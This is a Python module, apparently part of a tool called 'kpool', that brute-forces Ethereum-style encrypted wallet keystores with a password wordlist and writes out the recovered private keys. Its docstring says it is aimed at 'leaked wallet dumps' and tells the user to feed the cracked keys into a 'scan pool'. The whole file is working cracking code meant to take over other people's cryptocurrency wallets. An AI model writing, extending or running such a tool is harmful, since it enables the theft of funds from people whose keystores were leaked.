#!/usr/bin/env python3
"""keystores -- crack UTC/JSON (Ethereum-style scrypt) encrypted
keystore blobs with a password wordlist, and emit recovered privkeys.

Many leaked wallet dumps are NOT raw hex/WIF -- they're encrypted
keystore JSON (the "UTC/JSON" format also used by some multi-coin
tools). Format:

    {"crypto": {"cipher": "aes-128-ctr",
                "ciphertext": hex, "cipherparams": {"iv": hex},
                "kdf": "scrypt"|"pbkdf2",
                "kdfparams": {...},
                "mac": hex},
     "id": ..., "version": 3}

KDF: scrypt -> 32-byte derived key; pbkdf2 -> 32-byte (sha256, c>=1).
Layout: AES-128-CTR key = dk[0:16], iv from cipherparams;
dk[16:32] is the MAC key: mac = keccak256(dk[16:32] + ciphertext).

Usage:
    python -m kpool.keystores wallets.json --wordlist rockyou.txt \
        --out recovered.txt
    # wallets.json: a JSON list of keystore objects, or a .jsonl file
    # with one keystore per line, or a directory of *.json keystores.

Recovered lines look like:  <privkey_hex>  # <source-file>:<index>
Feed them into the scan pool via kpool.import_keys.
"""

import argparse
import hashlib
import json
import os
import sys

from Crypto.Cipher import AES
from Crypto.Hash import keccak


def _load_keystores(path: str):
    """-> list of (label, keystore-dict)."""
    out = []
    if os.path.isdir(path):
        for fn in sorted(os.listdir(path)):
            if fn.endswith(".json"):
                p = os.path.join(path, fn)
                try:
                    out.append((fn, json.load(open(p))))
                except Exception:
                    pass
        return out
    if path.endswith(".jsonl"):
        for i, line in enumerate(open(path, encoding="utf-8",
                                      errors="replace")):
            line = line.strip()
            if line:
                try:
                    out.append((f"{path}:{i}", json.loads(line)))
                except Exception:
                    pass
        return out
    data = json.load(open(path))
    if isinstance(data, dict) and "crypto" in data:
        return [(path, data)]
    if isinstance(data, list):
        return [(f"{path}:{i}", k) for i, k in enumerate(data)]
    return []


def _derived_key(crypto_: dict, password: str) -> bytes | None:
    kp = crypto_.get("kdfparams", {})
    kdf = crypto_.get("kdf", "")
    if kdf == "scrypt":
        try:
            return hashlib.scrypt(
                password.encode(),
                salt=bytes.fromhex(kp["salt"]),
                n=int(kp["n"]), r=int(kp["r"]), p=int(kp["p"]),
                dklen=32)
        except Exception:
            return None
    if kdf == "pbkdf2":
        try:
            return hashlib.pbkdf2_hmac(
                kp.get("prf", "hmac-sha256").replace("hmac-", ""),
                password.encode(), bytes.fromhex(kp["salt"]),
                int(kp["c"]), dklen=32)
        except Exception:
            return None
    return None


def _mac_ok(crypto_: dict, dk: bytes) -> bool:
    ct = bytes.fromhex(crypto_["ciphertext"])
    k = keccak.new(digest_bits=256)
    k.update(dk[16:32] + ct)
    return k.digest().hex() == crypto_.get("mac", "").lower()


def decrypt_keystore(ks: dict, password: str):
    """-> privkey hex or None."""
    crypto_ = ks.get("crypto") or {}
    if crypto_.get("cipher") != "aes-128-ctr":
        return None
    dk = _derived_key(crypto_, password)
    if dk is None or not _mac_ok(crypto_, dk):
        return None
    ct = bytes.fromhex(crypto_["ciphertext"])
    iv = bytes.fromhex(crypto_["cipherparams"]["iv"])
    pt = AES.new(dk[:16], AES.MODE_CTR,
                 nonce=b"", initial_value=int.from_bytes(iv, "big")
                 ).decrypt(ct)
    # plaintext = 32-byte privkey, optionally + 32-byte pubkey/hash
    if len(pt) < 32:
        return None
    return pt[:32].hex()


def iter_passwords(wordlist: str):
    for line in open(wordlist, encoding="utf-8", errors="replace"):
        w = line.rstrip("\n")
        if w:
            yield w


def main():
    ap = argparse.ArgumentParser(prog="kpool-keystores")
    ap.add_argument("keystores", help="json/jsonl file or directory")
    ap.add_argument("--wordlist", required=True)
    ap.add_argument("--out", default=None,
                    help="write recovered privkeys here (default stdout)")
    ap.add_argument("--limit", type=int, default=0,
                    help="max passwords per keystore (0 = all)")
    args = ap.parse_args()

    ks_list = _load_keystores(args.keystores)
    print(f"[keystores] {len(ks_list)} keystore(s), "
          f"wordlist {args.wordlist}")
    out = open(args.out, "w") if args.out else sys.stdout
    found = 0
    for label, ks in ks_list:
        crypto_ = ks.get("crypto") or {}
        kdf = crypto_.get("kdf", "?")
        n = 0
        for pw in iter_passwords(args.wordlist):
            n += 1
            if args.limit and n > args.limit:
                break
            hx = decrypt_keystore(ks, pw)
            if hx:
                print(f"[keystores] !!! {label} password={pw!r} "
                      f"kdf={kdf}", file=sys.stderr)
                out.write(f"{hx}  # {label}\n")
                out.flush()
                found += 1
                break
        print(f"[keystores] {label}: {n} passwords tried")
    if args.out:
        out.close()
    print(f"[keystores] done, {found} recovered")


if __name__ == "__main__":
    main()
